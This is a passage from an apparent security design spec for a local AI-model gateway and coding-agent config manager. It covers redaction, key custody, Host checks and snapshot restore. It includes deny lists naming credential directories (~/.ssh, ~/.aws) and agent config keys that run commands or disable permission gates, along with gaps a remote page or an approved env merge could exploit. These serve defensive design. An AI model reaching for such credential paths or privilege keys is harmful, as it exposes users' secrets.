  (`gateway_via_revoked:<agent>`), and the agent returns to a "bound but
  self-managed config" form that sync never touches again (when no kaya
  trace remains, sync never adds kaya config back).
  Accidental deletion / corruption always lands on the conflict side (the
  safe side — better a badge than deciding for the user).
- Privacy invariants are unaffected: the agent-binding projection still only
  includes bindings with `via_gateway == true`. A non-attached or unknown
  token no longer causes a 401 by itself; the request uses the unauthenticated
  catalog rules instead. Placeholders and aliases never leave the gateway,
  keys stay in memory, and zero-content auditing is unchanged.

**The Claude-exclusion toggle** (spec §7.3/§16-E2; 2026-10-14
strict-boundary re-meaning): by default bound claude-code traffic also goes
through the gateway (the complete privacy story: every byte any agent sends
to any model passes redaction); the "Claude direct" toggle in the Settings
gateway section (the persisted field stays `claude_direct`) means
**claude-code is not managed by kaya (excluded)** — no route projection, and
its expected config form is Revoke (kaya marker keys stripped, user-owned
config untouched), not a kaya-written direct config. **Claude
subscription OAuth is never custodied** (Anthropic ToS explicitly forbids
intermediation — a red line): claude-code itself does its own `/login` and
the OAuth stays in the CLI's own keychain; Phase 1 only serves agents with a
**bound entry** (config projection takes bindings as the sole source of
truth — an unbound agent gets no kaya-written config); OAuth custody and
pass-through of unbound forms are deferred to later phases (since Phase 3,
2026-10-17, Kimi device-flow OAuth goes through the unified resolver — the
token still lives only in the local keychain and the gateway receives only
the resolved bearer; OpenAI / Anthropic OAuth remains a coming placeholder,
neither startable nor custodied).
**Routing semantics (Phase 1.6, 2026-10-14, stated plainly)**: beyond the
binding projection, a request whose alias matches a same-family entry in
the **full library catalog** is routed to that entry and injected with its
key (`resolve_alias_route`; unknown or cross-family aliases get a
structured 400 fail-closed) — "who can spend which entry's key" is decided
by catalog + alias, regardless of whether that entry is currently bound.
This matches the key-residency paragraph above (all entries' keys reside
in gateway memory) and the local threat-model paragraph. Likewise, a bound agent whose entry
has **no usable credential** (empty API key / OAuth not signed in or expired)
lands in Revoke even with the gateway enabled and attached (via=true), with
a warn-level note (`gateway_no_key_revoked:<agent>`) on the round that
revokes, plus a panel hint (2026-10-14 review follow-up; since the 2026-10-18
review, the OAuth credential test is **non-empty local access token + not
marked expired + allowlisted endpoints**, with zero network access. `expired`
is treated as no credential for gateway route injection, Chat resolution, and
the agent config's expected form; signing in again clears the marker and
restores gateway form): the gateway has no credential to inject, and a
placeholder token would only shadow the agent's own auth fallback (an
outbound request with no real credential injected gets a silent upstream
401).

**Deviation from the existing PII rules (decided 2026-10-13, stated
plainly)**: the spec §6.6 draft included IP addresses in structured PII, but
**Phase 1 does not implement IP detection** — IPs are high-frequency and
low-sensitivity in coding traffic (mostly loopback / RFC1918), public-IP
classification needs range logic, and the cost is disproportionate for
Phase 1; the IP row in the spec is registered as a deviation, to be
re-evaluated in Phase 2. **Consequence: public IPs in gateway-forwarded
requests (e.g. the user's infrastructure addresses) leave unredacted**;
individual addresses can be covered manually via the user token map. Chat
scrub's existing behavior is unaffected by this deviation.

The gateway listens on `127.0.0.1`. The app enables its internal listener by default. Ordinary client access and the anonymous model catalog require separate authorization. Upgrades retain verifiable client-access preferences. When ordinary client access is enabled, callers that can reach the port can use configured upstream quota by supplying a unique model alias. Valid legacy tokens identify their original routes and Codex capabilities. Upstream API keys and OAuth credentials come from the keychain and live in the gateway’s in-memory snapshot.

Built-in Chat, auxiliary calls, and Codex runtimes use memory-only short-lived capability credentials with the reserved prefix `kayacp_` (hard-capped TTL `<= 900s`, `ZeroizingToken`, with only the SHA-256 `token_key` stored in snapshots — never persisted to disk, logs, audit, or IPC), issued across the closed `ConsumerKind` set (production: `CodexMainChat`, `CodexSupervisor`, `NativeKayaChat`, `NativeAux`, `NativeIm(Feishu|Wecom|Slack|Remote)`; plus test/qualification-only `CodexSidecar`). Each grant strictly binds the exact listener endpoint (`127.0.0.1:<port>`), OS process identity (PID + start time), opaque `scope_id` and full route identity, and snapshot `revision`; any `kayacp_` verification failure is rejected locally with zero upstream egress. Cross-platform `find_socket_owner` boundary: `Native*` perform real OS socket-owner lookup on macOS, Windows, and Linux (other unknown platforms return `Unsupported`, never shortcutting loopback), whereas `Codex*` consumers run `find_socket_owner` only on macOS and fail closed with `Unsupported` on all non-macOS platforms. `POST /_kaya/builtin/chat` accepts only `POST` requests issued for `Protocol::BuiltinChat` by `NativeKayaChat`, `NativeAux`, `NativeIm(Feishu|Wecom|Slack|Remote)` (rejecting external `kayagw_*` placeholders, non-`POST` methods, and all `Codex*` consumers): `NativeKayaChat`, `NativeAux`, and `NativeIm(...)` require login plus `builtin_chat` paid-plan entitlement (`ChatPrincipal::capture` + `BuiltinChatAuthorization` re-verified on grant, token refresh, and send). `CodexSupervisor` binds `SupervisorBudget`. All internal consumers hard-reject ChatGPT subscription routes (`UpstreamFlavor::ChatgptResponses`).

Every route, including health checks, also has a **Host boundary** before
routing or body processing. Only `127.0.0.1:<port>` and `localhost:<port>`
for the current listener port are accepted (hostname comparison is
case-insensitive); a missing, spoofed or wrong-port Host returns 403
`kaya_gateway_host` with zero upstream traffic. This blocks forged-authority
DNS rebinding, but **is not a complete browser isolation boundary**. A remote
web page can still target `http://127.0.0.1:<port>` or
`http://localhost:<port>` directly. A GET without custom headers, or a POST
with valid JSON labeled `text/plain`, may be sent as a CORS simple request
without a preflight; Content-Type is not a security boundary. Whether the
page can read the response depends on CORS, Private Network Access and the
actual browser environment, so the Host check must not be described as
eliminating every remote-web response-reading path. The accepted surface is
tokenless local-process calling plus the residual risk of remote pages
calling loopback directly and, where browser policy permits, reading the
response. No caller is inherently trustworthy, and this surface is not
risk-free.

**Strict takeover and whole-section snapshots (2026-10-19, full-catalog
takeover, spec
`docs/superpowers/specs/2026-10-19-agent-gateway-full-catalog-takeover-design.md`
§7/§8/§13)**: once an agent is attached via the gateway
(`via_gateway=true`), kaya manages that agent's **model surface only**
(provider blocks / kaya model entries / default-model pointers / native
picker·catalog model lists / opencode's `enabled_providers` hiding gate);
permissions / hooks / MCP / plugins / tune and other user settings stay
untouched. Semantics and privacy invariants:

- **Snapshot v2 (whole sections)**: the pre-takeover per-key snapshot is
  extended to "keys + whole sections" (kimi's `providers` / `models`
  tables, opencode's `provider` section / `enabled_providers`, codex
  base's corresponding keys) — `~/.kaya/agent-config-snapshots/<agent>.json`,
  **directory 0o700 / file 0o600 atomic writes**; contents hold user
  originals (possibly including a self-configured third-party gateway's
  base_url / token) and **never enter logs / audit / debug dumps**;
  `agent-config-snapshots/**` is **explicitly excluded** from every
  diagnostic bundle / debug export / support file (locked by tests).
- **Per-agent file lock + snapshot generation**: each agent has one file
  lock (`<agent>.lock`, `create_new` + stale-lock cleanup) covering the
  whole critical section (read config → capture snapshot → write config →
  read-back verify); **an existing snapshot is never overwritten** (two
  concurrent instances reuse it instead of clobbering each other's
  pre-takeover originals); all locked writes are tmp+rename atomic.
- **Deletion-style takeover (kimi) and merged restore (spec §8.5)**: non-kaya
  entries that existed at takeover are snapshotted then removed/hidden;
  entries added after takeover are kept. Restore (Revoke / gateway stop /
  exit write-back / boot crash reconcile — four paths sharing one
  implementation) only re-adds entries missing from the snapshot, with
  **current values winning** (trace `snapshot_merge_kept_current`, info
  level); read-back mismatches log `snapshot_restore_mismatch` (counts
  only, never names). Restore writes via `write_atomic` and produces
  **no `.bak`** — `.bak` only appears on the two pre-existing paths
  (regular config writes and the v1→v2 snapshot upgrade); this is the
  final ruling that resolves the literal tension with the earlier "write
  `.bak` before restore" line (see spec §8.4).
- **v1 snapshot compatibility and v1→v2 upgrade**: a v1 snapshot (no
  sections) can always complete Revoke (pure strip + key write-back,
  logging info `snapshot_v1_no_sections`, never blocking); the first sync
  upgrades it — non-kaya whole sections are captured into v2 sections and
  the original v1 file is kept as `<agent>.json.v1.bak`; on capture
  failure the non-kaya entries are **not** deleted.
- **Diagnostic exclusion**: snapshots (including `.v1.bak`) share the
  same 0o600 permissions and the whole directory is excluded from
  diagnostic exports — the snapshot is the single stated exception to
  "real keys never hit disk", protected by the `~/.kaya` domain
  permissions (§8.2 table).
- **Fail-closed outbound**: after full-catalog takeover, agent content
  requests (including internal side tasks — claude's small-fast / haiku
  title-generation keys, codex compaction/summary, and opencode titles)
  must carry a `kaya/<alias>` by default. A bare model name is rejected at
  the gateway with 400 `kaya_gateway_unmanaged_model` (self-explaining
  error body: code / message / hint / docs_url) and never forwarded;
  `GET|HEAD /health` and `/healthz` are answered locally with 200, require
  no token, and are neither counted nor audited. Gateway rejection logs
  record only the reason category — never the body or model name.
  - **The only narrow exception is an explicitly globally taken-over Codex
    bound to ChatGPT Responses**: the base provider carries the internal
    header `x-kaya-codex-global-takeover: 1`. The ordinary `--profile kaya`
    explicitly carries the disabled value `0`, preventing Codex's deep merge
    from inheriting the base's enabled value. Bare built-in model names are
    accepted only when the Codex placeholder token, the enabled header, and
    the ChatGPT Responses binding are all present. Metadata, other
    agents/providers, and ordinary third-party tools still reject bare names
    with 400. The header is reserved, stripped before forwarding, never sent
    to OpenAI, and cannot be injected through provider custom headers.
- **Boundaries and known limitations (stated plainly)**:
  - After the v1→v2 library migration, a `slug=None` model in an existing
    v2 store is a **transitional state** — it is backfilled by
    `ensure_model_slugs` on the next upsert of that provider; there is no
    boot-time sweep (until backfilled, multi-model rows of that provider
    resolve through the legacy fallback-alias double lookup; with ≥2
    enabled models in the family the gateway rejects with
    `RejectAmbiguous` 400, and the picker advertises only when the family
    has exactly one).
  - For metadata passthrough (e.g. anthropic `count_tokens`), a request
    body carrying a resolvable `kaya/<alias>` goes **upstream with the
    alias as-is** (metadata semantics = route unchanged, passthrough);
    only content requests rewrite the alias back to the real model.
  - Snapshot `.v1.bak` files are **deleted together with the snapshot
    after a successful restore** (the user's original values are already
    written back, so the backup is only a redundant **plaintext copy of
    the user's keys**); on a failed restore they are **kept** (they may
    be the last copy of the user's original values). A corrupt snapshot
    (file present, unparsable) is surfaced by boot reconcile as a
    `snapshot_corrupt:<agent>` warning and the **file is kept** (not
    silently skipped, never auto-deleted); the restore-write `Err`
    branch **retries once** as the spec requires (the snapshot is kept;
    only after two failed rounds is `snapshot_restore_failed` reported).
  - **Deleting / overwriting a user's own values always requires that they
    are recoverable** (2026-10-20, one contract covering three surfaces):
    - **Root cause (capture side)**: the takeover snapshot's "the
      pre-takeover state is unknown" placeholder semantics apply **only to a
      config that is already in kaya shape**. The capture argument is the
      **real on-disk kaya-marker state** (a failed marker read fails closed
      to "not a placeholder"): no marker means the config is the user's own
      → the capture is a **real capture** and the user's original values
      (`env.ANTHROPIC_API_KEY` / `env.ANTHROPIC_BASE_URL` /
      `env.ANTHROPIC_MODEL`, kimi's `default_model`, opencode's `model`,
      and the whole provider/model sections) go into the snapshot verbatim
      → deleting or overwriting them during takeover is **recoverable** (a
      detach or crash reconcile writes them back). Deleting / overwriting
      while the snapshot lacks the user's original values is an
      unrecoverable data loss.
    - **Consumer side (deleting a key)**: claude's
      `env.ANTHROPIC_API_KEY` is removed **only when the snapshot holds the
      exact on-disk value that would be deleted**; a missing or stale
      snapshot means the key is **kept** and a
      `claude_user_api_key_kept:claude-code` warning is left.
    - **Consumer side (overwriting keys)**: endpoint / model-pointer managed
      keys (claude's `env.ANTHROPIC_BASE_URL` / `env.ANTHROPIC_MODEL` /
      `model`, kimi's `default_model`, opencode's `model`) are overwritten
      only when the config is **already in kaya shape** or a **real capture
      snapshot** exists; with neither (snapshot missing / placeholder
      only) they are **not overwritten this round** — only the kaya-owned
      namespace is written and a `takeover_not_restorable:<agent>` warning
      is left.
    - The deletion-style takeovers (kimi foreign entries / opencode foreign
      provider blocks / codex base) likewise require a usable snapshot:
      without one only the kaya namespace is written and nothing is deleted.
    - **Values the user changed afterwards** are handled by the §17.4 drift
      ruling (marker present + values changed → conflict, no overwrite); the
      gates above only cover the "snapshot missing / placeholder" class.
  - **Real-device checklist** (before release): the claude `--settings`
    isolation file's compatibility floor on older claude versions; the
    opencode `enabled_providers` gate version threshold (currently a
    1.18.0 heuristic); the codex catalog vision modality field
    (2026-10-20 batch one now overwrites `input_modalities` from the
    model's effective vision value — the field name is taken from the
    locally measured `codex debug models --bundled` output; the bundled
    catalog has **no** `supports_vision` field; a wrong field name breaks
    catalog parsing, so real-device confirmation is still required).

**Batch-one additions (2026-10-20, model gateway × agent-config usability
batch one, spec
`docs/superpowers/specs/2026-10-20-agent-gateway-usability-batch1-design.md`
§4/§5/§6/§9/§10)**: the gateway side gains three capabilities — provider-level
custom headers, a session fingerprint, and an upstream-hang guard — plus a
desktop-side provider connectivity self-check and projection-diagnostic
transparency. Privacy posture:

- **Provider-level custom headers `extra_headers` (quasi-sensitive)**: the
  model library v2 `ModelProvider` gains `extra_headers`
  (`BTreeMap<header name, value>`), persisted with the library file
  `~/.kaya/model-library.json` (0o600 atomic write — same permission as the
  existing library file). **Values are treated as quasi-sensitive**: they
  never enter app_log / audit / debug dump / LLM context; header names /
  values leave **zero trace** (the injection helper returns a count, but the
  caller currently **discards** it — not even "N headers injected" is
  recorded). **This batch ships no UI control**: the values only reach the
  library file through the catalog prefill (the OpenCodeGo / OpenCode
  presets ship `x-opencode-session = $KAYA_SESSION_FINGERPRINT` in the
  overlay; a user may also edit the library file directly). Values cross IPC
  into the WebView runtime mirror for draft round trips, but are not rendered
  or persisted in localStorage, logs, audit, or LLM context. All semantic
  validation lives in the Rust-side upsert funnel. If a UI is added later it must warn "do not
  store API-key-like credentials here — use the API Key field for
  credentials".
  - **Reserved-name validation**: header names may not be `authorization` /
    `x-api-key` / `host` / `content-length` / `connection` /
    `transfer-encoding` / `accept-encoding` / `keep-alive` / `te` /
    `trailer` / `upgrade` nor the `proxy-*` prefix (the **same table** as
    the gateway's hop-by-hop strip surface, single source
    `is_reserved_extra_header_name`), and must be ASCII tokens ≤64 chars;
    values ≤512 bytes with no control characters. Validation lives in the
    model-library upsert funnel — **invalid entries are refused**.
  - **Injection order**: after tokenization → auth injection →
    `inject_extra_headers` → the placeholder hard assertion. The injected
    header names / values **also pass the placeholder assertion**: neither
    the placeholder token (`kayagw_`) nor the alias form (`kaya/`) may ever
    leave the gateway (byte-level substring search, so an invalid-UTF-8
    header value cannot bypass it). If the inbound request already carries
    the same header name (case-insensitive) the injection is **skipped**
    (the agent's own header wins; end-to-end pass-through semantics
    unchanged). An injection failure (illegal header value / sentinel
    evaluation failure) degrades to "skip that header" and **never blocks
    the request**.
  - **Custom headers never land in agent config**: they are a **routing
    attribute**, injected by the gateway on the outbound path per provider
    — a header written into the agent config would be passed through to
    *every* upstream provider (MiniMax's header leaking to DeepSeek). The
    strict boundary is unchanged.
- **Session fingerprint `$KAYA_SESSION_FINGERPRINT`**: a custom header value
  may carry a dynamic sentinel, evaluated per request into a session
  fingerprint = SHA-256 (the `system` field plus the first user message of
  the **tokenized** body, recursively stripping `cache_control`), first 32
  hex chars, prefixed with `kaya-`.
  - **One-way**: SHA-256 is not reversible; the fingerprint **does not map
    back to content** and contains no reconstructable fragment of the body
    (tokens are content-addressed HMACs — the true value never leaves the
    hash).
  - **Never leaves the gateway**: the fingerprint travels only as the value
    of an outbound custom header to **that provider's own endpoint**; it
    never enters logs / audit / debug dump / LLM context.
  - **Fallback is not persisted**: a non-chat body or a failed evaluation
    falls back to a route-level stable random value (`kaya-<uuid>`, living
    with the `EntryRoute`, **never written to disk**; it is re-minted on
    every snapshot assembly, so it is unpredictable across snapshots —
    session affinity is carried by the body fingerprint; the fallback only
    guarantees "there is a value to send"); an unknown `$KAYA_` sentinel
    skips that header — the sentinel literal is never sent out.
- The gateway strips hop-by-hop headers from both requests and responses on
  general routes, parsing the comma-delimited values of all `Connection`
  fields and removing each valid named header while skipping malformed names.
  For the built-in Yunhou `/chat` channel (both Codex `ResponsesToChat`
  adapted requests and native internal consumers), the gateway enforces a
  strict bidirectional closed-set HTTP header projection: outbound request
  headers are built from an empty header map containing only the
  gateway-injected active route `Authorization: Bearer` header and fixed
  protocol negotiation headers `Content-Type: application/json`, `Accept`
  (`text/event-stream` for streaming or `application/json` for non-streaming),
  and `Accept-Encoding: identity` across initial requests, 401 refresh
  replays, and retries (never forwarding inbound client session, thread,
  window, cookie, or user-agent metadata headers); inbound response headers
  retain only a reconstructed static `Content-Type` and at most one
  format-validated `Retry-After`.
- A **shared 300-second upstream deadline** covers response headers, waiting
  for OAuth refresh after a 401, SSE detection, and reading non-streaming
  bodies. Expiry returns a structured 504. Once the gateway identifies SSE,
  it monitors the gap between received bytes with the timeout in
  `stream_idle_timeout_secs` (120 seconds by default). Successful non-streaming and
  adapted error responses are read in chunks with a 64MiB cumulative body cap,
  including any SSE-sniffing prefix. Exceeding it stops reading and returns a
  protocol-shaped 502 `kaya_gateway_upstream`, records `upstream_error`, and
  includes no response original in the error. Non-streaming responses larger
  than 256 KiB or requiring restoration are processed on blocking workers.
  Non-streaming usage, terminal classification and protocol conversion share
  an upstream JSON parse. Native recovery uses that parsed value and recovery
  after conversion uses the adapted value directly. The encoded-size limits
  apply after conversion and again after recovery.
  Outbound adaptation, usage options and native ChatGPT history normalization
  reuse the request JSON tree after privacy processing.
  OAuth replay reuses the fingerprint for the same outbound body. Replacing
  the body resets the calculation, and each attempt uses its own route fallback.
  The initial calculation validates the full outbound body in one pass, retains
  only the top-level `system` and the first `user` message, and writes their
  canonical JSON directly into the hash.
  The worker retains the forwarding permits if the client cancels. Large
  request bodies use the same scheduling when a session fingerprint is needed.
  Agents have 30 seconds to upload a complete request body to the local
  gateway. A content upload with no non-empty data for 5 seconds receives
  HTTP 408 and releases its forwarding permit.
  The gateway requests `Accept-Encoding: identity`. If the upstream sends an
  encoded body anyway, it returns a protocol-shaped error and preserves the
  upstream error status and `Retry-After`.
  On a stream break, Anthropic receives `event: error` and Chat receives an
  error chunk followed by `[DONE]`. Responses receives `response.failed`
  with the delivered response ID and next sequence number, or a standalone
  `error` before a response ID is available. When a native SSE stream breaks
  mid-event, the gateway closes it without completing that event, so a partial
  tool or success terminal cannot take effect. When converting upstream Responses
  to Chat or Anthropic, an unterminated SSE event at EOF cannot supply text, a tool
  call, or a successful terminal. The app_log warnings
  `gateway_upstream_idle_timeout` / `gateway_upstream_stream_error` /
  `gateway_upstream_nonstream_timeout` / `gateway_upstream_headers_timeout`
  are **zero-content**: no body, no
  URL, no key, no response payload. All four carry the `route_entry` =
  `<provider_id>:<model_id>` of the effective route — the **model id is
  configuration metadata and may be carried** (same posture as the model
  ids in `gateway_projection_excluded` below); it is not "content". Only
  the three timeout events carry seconds (`idle_secs` / `timeout_secs`); the
  break event `gateway_upstream_stream_error` records **no seconds** (a
  break has no idle window to measure). The counters surface through
  `gateway_get_status` as `upstream_timeouts` / `upstream_stream_errors`
  (pure counts).
- **Chat inbound stream-failure diagnostics (2026-11-22)**: in the
  Chat→Responses adapted stream, when the upstream emits an explicit
  `event: error` / `response.failed`, ends cleanly at an event boundary with
  no terminal (truncation), produces an unparseable event (non-UTF-8 /
  non-JSON), or exceeds the per-event / total stream limits, the forwarding
  layer settles the request — restore counts, real usage accounting, and the
  `upstream_error` request event (keeping the true upstream status) — **before**
  yielding the error terminal frame, and closes the upstream read immediately
  instead of waiting for EOF / idle (the client closes the body as soon as it
  sees the error frame; the failure must not be misrecorded as `client_aborted`
  by the Drop fallback). The app_log warning
  `gateway_chat_responses_stream_failed` carries only fixed keys: `agent` /
  `route_entry` / `reason` (fixed codes: `upstream_error_event` /
  `upstream_response_failed` / `missing_terminal` / `invalid_event_utf8` /
  `invalid_event_json` / `invalid_tool_call` / `event_limit` / `stream_limit`) / optional
  `request_id` / optional `upstream_code` (whitelist static strings only:
  `server_error` / `invalid_request_error` / `rate_limit_exceeded` /
  `context_length_exceeded` / `invalid_prompt`; unknown codes are omitted) —
  **zero-content**: the upstream `message` / `param` are neither read into
  diagnostics nor recorded, and arbitrary code strings never pass through.
- **Projection-diagnostic transparency (2026-10-20 batch one §5)**: models
  excluded by the four projection conditions are no longer dropped silently
  — `gateway_get_status.projection_diag` returns per-agent detail
  (provider_id / provider_name / model_id / reason). **Model ids are
  configuration metadata and may be carried** (so the user can see *why* a
  model was not wired in); but the app_log event
  `gateway_projection_excluded` records **only counts and the reason
  distribution, never a model-id list** — the same zero-content posture as
  the audit trail.
- **Provider connectivity self-check `model_provider_test_connection`**: a
  desktop-side command whose semantics are "can the endpoint complete one
  HTTP round-trip" —
  - **Credentials only enter the auth header**: `Authorization: Bearer`
    (api_key for chat/openai and **all** protocols for OAuth) or `x-api-key`
    + `anthropic-version` (api_key + anthropic); local endpoints (Ollama /
    vLLM class) may be probed without a key. Credentials never enter the
    URL, the body, or the log.
  - **Response body ≤64 KiB, read then discarded**: not parsed, not
    persisted, not logged. The verdict is fixed **the moment the headers
    arrive** (a stalled body must not turn an already-answered 200 into a
    timeout).
  - **Any HTTP response counts as "endpoint reachable"**: 2xx/3xx → `ok`;
    401/403 → `auth` ("reachable, credentials may be invalid"); anything
    else → `http_status` + `http_status:<code>`; timeout → `timeout`;
    transport failure → `network`; OAuth not signed in / expired →
    `skipped_oauth` (**zero network**). It **does not validate model
    availability**, **does not write the library**, and has no polling.
  - **Fixed sentinel error family**: pre-flight failures (library read /
    keychain read / no endpoint / illegal base_url / missing key for a
    remote endpoint / provider not found) all reuse the `model_fetch_*`
    sentinel family; raw error strings **never reach the wire** (the
    frontend localizes by sentinel). The app_log records only
    `{provider_id (clamped), status, latency_ms, error}` — URL / key / body
    never enter the log.

### 7.12 Desktop Verification: trace / evidence / read-only queries (2026-11-10)

The trace, evidence queries, and backend-log `verify` segment produced by
`npm run dev:verify` (isolated-test build + official embedded WebDriver + a fixed
scenario closed set) may carry **structural metadata only**:

- **Fixed field whitelist for trace lines (`trace.jsonl`)**: `action_seq` (action
  sequence number), `run_id` / `scenario_id` / `revision` (run and
  action identity), `route` (W3C closed-set route, ≤64 chars), `started_ms` /
  `duration_ms` (timestamps and elapsed time), `outcome` (`ok|error|unknown` closed
  set), `w3c_error` (fixed error code, ≤128 chars), `bytes_in` / `bytes_out` (byte
  counts), `testid` (closed-set identifier). The query side applies strict
  projection: unknown keys / malformed shapes are flagged `degraded`, never passed
  through wholesale.
- **The W3C error envelope is `{ok:false, code, stage}`** (not an `error` key):
  `code` is a fixed error-code vocabulary (e.g. `read_only_failed` /
  `writer_mismatch` / `writer_store_contended` / `verify_baseline_unknown` /
  `agent_runtime_not_idle` etc.), and `stage` is a fixed probe-stage closed set. It
  never carries free-text error messages, free-text selectors, upstream error
  messages, or request/response bodies.
- **The native probe's structured DTO `{value, error}`** (exactly one non-empty):
  `value` is a **closed-set field value** (thinking levels / permission presets and
  similar fixed tokens; a fixed `unknown` when no mapping exists), `error` is a fixed
  error code. It is the only narrow outlet for the current turn's real field value:
  available only under the `isolated-test` feature, behind per-agent / per-field
  closed sets; **feature-off rejects with a fixed code and production behavior is
  unchanged**; the probe is a read-only interaction — it changes no config and
  creates no coordination Effect / Claim.
- **`RuntimeIdleProof.sample_seq`** (surfaced by the read-only re-issue status
  query): a globally monotonic issuance sequence number — each time the watcher
  re-issues an idle proof it takes a new number. The verification chain uses it to
  tell a pre-probe stale proof apart from a post-probe re-issued one (under
  same-fingerprint saturated re-rendering, timestamps / fingerprints are
  indistinguishable). The same query also surfaces structural metadata such as
  `elapsed_ms` (sample age). **sample_seq is pure structural sequence number; it
  carries no frame content, fingerprint, or screen text**; the `Debug` impl does not
  expose them either.
- **run / action ids and config paths**: `run_id` is a 12-char lowercase hex string
  (a synthetic identity, no device information); `action_seq` / `revision` are
  bounded integer sequence numbers; paths in evidence projections reach only
  **config roots and allowlist prefixes** (e.g. `.codex/`,
  `.local/share/opencode/`) for out-of-bounds-write determination, **never config
  content**. The report (`~/.kaya-dev-home/reports/<checkout>/<run>.json`,
  0700/0600) likewise contains only structured verdicts and counts.
- **Explicitly excluded**: terminal content / screen tails, typed text (input text
  typed into the TUI), config content / config values, tokens / OAuth credentials /
  API keys, free-text errors. The connection file's token is used only to validate
  the file's shape and never enters any tool output; the evidence MCP has no
  arbitrary-path entry (fixed operation closed set + in-root realpath validation +
  symlink refusal + bounded output).
- The feature-off rejection and synthetic-secret boundaries are unchanged:
  synthetic fixture credentials never enter any log / trace / report / tool output;
  the release build (without isolated-test) registers no verification listener at
  all, so none of these channels exist in production.

### Agent context layering (2026-09-24)

- **Activity ledger and location injection**: watcher events (whose payloads
  have already passed scrub at the pipeline exit) keep a rolling window of
  the latest 20 state summaries per agent inside the registry; together with
  the working directory verified for that collaborative agent process and its start time, pane project labels
  (user-entered), and kaya's own dispatch records, they are injected into
  the LLM context through the existing fingerprint dedup. The trust level
  matches the situation block above and adds no new exfiltration surface.
  The registry is purely in memory and never written to disk. This statement covers only the watcher registry / activity ledger; the separate SQLite boundary for coordination events and project path metadata is described in “Coordination events and project metadata” above.
- **agent_report tool**: reads the tail of `~/.kaya/terminal/<tab_id>.log`
  on demand (64 KB by default, 256 KB cap) — a widened terminal_read window
  at the same trust level. Privacy invariant: output first goes through
  AnsiCleaner to reconstruct terminal line overwrites (`\r` / `ESC[K` /
  `\x08` / wrap-joining, so zsh redraws cannot shred secrets into
  fragments), then through output scrub (~30 secret/PII regex classes plus
  whole-PEM redaction); the ordering is locked by tests.

**list_dir directory listing (sandbox + hard-denied credential dirs)**: chat's
`list_dir` tool can only list directories inside the union of `cwd ∪ home ∪
~/.kaya/` (component-wise prefix comparison after canonicalize, so symlink
escapes are denied too), and it **returns filenames only, never contents**.
Since 2026-10-04, credential directories under home (`~/.ssh` / `~/.aws` /
`~/.gnupg` / `~/.docker` / `~/.kube` / `~/.azure` / `~/.password-store` /
`~/.config/gh` / `~/.config/gcloud` / `~/Library/Keychains`, and any of their
subdirectories) are **hard-denied** (previously the only guard was a
prompt-level request in the tool description) — enumeration is information
disclosure: once `id_rsa` is known to exist, an attacker can target it in a
follow-up call.

**Agent config file read/write (2026-08-17, P2-F1; codex 2026-09-08)**: chat's
`agent_config` tool can read and modify the CLI config files of the four
supported coding agents: claude-code → `~/.claude/settings.json`, kimi-code →
`~/.kimi-code/config.toml`, opencode → `~/.config/opencode/opencode.json`,
codex → `$CODEX_HOME/config.toml` (`CODEX_HOME`, or `~/.codex` by default).
- **Reads**: `action="read"` output is first masked by key name (keys named
  key/token/secret/password show only the first 4 chars + `***`), then passed
  through the secret scrubber as a safety net (secrets under non-matching key
  names never reach the model either).
- **Edits require explicit approval**: `action="edit"` is a persistent write —
  every edit lands only after you approve the grant card in the chat. The card
  shows only the target file path and the top-level **key names** being merged
  (patch values may contain secrets and are never put on the card or in the
  event). The grant lives in memory, bound to the (conversation, agent) pair —
  a new chat session asks again, and an app restart clears all grants. Without
  a grant the model only gets a "waiting for user approval" marker and no
  bytes are written.
- **Backup before write**: every write first backs up the previous version to
  `<file>.bak`; the deep merge preserves existing fields the patch does not
  mention.
- **Execution/privilege-escalation top-level keys are always refused**
  (per-agent deny table since v2.1.10; codex table added 2026-09-08): these
  keys can bind arbitrary commands to the agent's later runs or disable the
  agent's own permission gate entirely; merge requests containing them are
  denied outright (no grant card is even shown) — edit the config file
  manually instead. Deny tables: claude-code → `hooks` / `statusLine` /
  `apiKeyHelper` / `enabledPlugins` / `permissions`; opencode → `hooks` /
  `plugin` / `mcp`; codex → `hooks` / `approval_policy` / `sandbox_mode` /
  `sandbox_workspace_write` / `rules` / `mcp_servers` / `notify` / `projects`;
  kimi-code and any other agent keep the generic floor `hooks`.
- **Model-identity keys are refused the same way (2026-09-10)**: claude-code's
  `model` / `modelPicker` plus the 12 keys inside its `env` sub-table
  (`ANTHROPIC_BASE_URL` / `ANTHROPIC_MODEL` / `ANTHROPIC_AUTH_TOKEN` /
  `ANTHROPIC_API_KEY` / `ANTHROPIC_SMALL_FAST_MODEL` /
  `ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL` /
  `ANTHROPIC_DEFAULT_{OPUS,SONNET,HAIKU}_MODEL_NAME` /
  `CLAUDE_CODE_MAX_CONTEXT_TOKENS`, case-insensitive, reported as a dotted
  path), kimi-code's `providers` / `models` / `default_model`, opencode's
  `provider` / `model`, and codex's `model` / `model_provider` /
  `model_providers` / `model_catalog_json` are denied outright before the
  grant gate — the file and its `.bak` are left untouched. The model library
  (Settings → Models) is the only way in: an agent config file is a
  projection of a library entry and is written by kaya alone. The refusal
  text points at the model library and never tells the user to hand-edit the
  config file. This absorbs codex's `model_providers`, so the earlier nested
  backstop `model_providers.<id>.auth` (final review, 2026-09-08) is gone
  (no dead code; `denied_patch_nested` stays as an extension point and
  currently always returns `None`). The grant-commit command
  `agent_config_edit_respond` **deliberately does not** check these keys:
  they are already denied before the tool-level grant gate and can never
  enter the grant set — adding a check there would change the security gate's
  "approved key set" semantics for no reachable gain. `action="read"` is
  unaffected: the model can still see the currently effective base_url /
  model when diagnosing config problems.
  - **Boundary (final review, 2026-09-10 — stated as-is)**: `env` sub-keys are
    refused on a **whitelist basis** — only the 12 keys listed above are
    denied; every other `env.*` sub-key **remains writable** (for example
    `ANTHROPIC_BEDROCK_BASE_URL` / `ANTHROPIC_VERTEX_BASE_URL` /
    `CLAUDE_CODE_USE_BEDROCK` / `CLAUDE_CODE_USE_VERTEX` /
    `CLAUDE_CODE_PROVIDER_MANAGED_BY_HOST`, which redirect the agent to a
    Bedrock/Vertex endpoint or change provider ownership — arguably the same
    class of risk, but turning them into an `env`-prefix rule would change the
    semantics of the security table and deserves a decision of its own rather
    than being folded into this change). Second, also stated as-is: the grant
    card lists **top-level key names only** (here, the single word `env`) and
    does **not** expand sub-keys — so once you approve an `env` merge request,
    its sub-keys are not visible to you. To tighten this boundary, extend the
    `denied_model_identity_keys` enumeration first and then update this table.
- **Dangerous environment variables are refused the same way (2026-10-04
  review M2; keys extended in independent review I5)**: grants bind to
  **top-level key sets** — approving `env` once lets the model write any
